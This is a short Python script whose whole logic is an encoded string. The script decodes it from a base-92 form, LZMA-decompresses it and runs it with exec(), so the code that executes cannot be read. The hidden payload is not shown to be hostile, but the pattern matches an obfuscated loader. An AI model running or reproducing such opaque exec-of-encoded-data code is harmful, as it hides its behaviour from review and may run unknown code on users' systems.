#v3g 101fb43c63c95edb
import lzma
s="-K0RSB2j+G&{tIKJ8g!4($o5/i_zKZT5,<lI'G|w24Q)?Rw5hGCynIw'QiakKfX:iRaP2,:K&`Z+kLboeqXIAZ790!@[1~~[{vY~&Qo57bCMU1Pn5'nl/lLLpaha,LBBCh*x~5dX),mk$,YsLw3-i_,#L_*7?/sg,esW[Ti^l]kUa2$OPO}RbRePUimq0wi>_S?Pp-V+ehGzPC}gN#;B/A1i>E-_,#C)T3pW@T!tHW`VW^<Mf8WF%jF25t*NE_B>f[M'PUOQt:ArTw3V>C!'@_'`../]d|@WP0z5&LqF_h-1K!P|WSlRt(Mo!lep&0LNirRpj@4/uHi/DI~dpeB;tj6%WM!@O_,~^aa?2G_Q;..UaTw0UOVa<R(!_4&2:Mb|WJkubT@ySu@IxxR$Qk#;QHRyseZB*MI${$YBQOJ*d5C3G#<d3Z)>vfS(`&P=-T@V&]`^ok,kOLc!M2n}fV7;<:bp:i|gUvg75>:T'M{CcF{o['p$Q9Xy2)k{QvBs=5Odnan)-(:bT({=(M,xnF(z7-nLi,(_UYly!Z)dA{eV^]8E:$);e~<2q:yGsbQr5'*XkBij&'m~suOAG>%y2#,JEbL5toW|g|P!#<&jJIoGOvLuz0:sv#DFFXv*9dZfzT8<=#~Eiu:1|1VO'>y*M@R,Rk4'e3pUY!C>4A3;G^/yHH({e;ah?njNvJcAAuOm7e;hJsZu+W#nQy.[(cv@Iwmc~dlQL{e"
n=0
for c in s:o=ord(c);n=n*92+(o-33)-(o>34)-(o>92)
exec(lzma.decompress(n.to_bytes(597,"big"),3,None,({"id":lzma.FILTER_LZMA1},)))
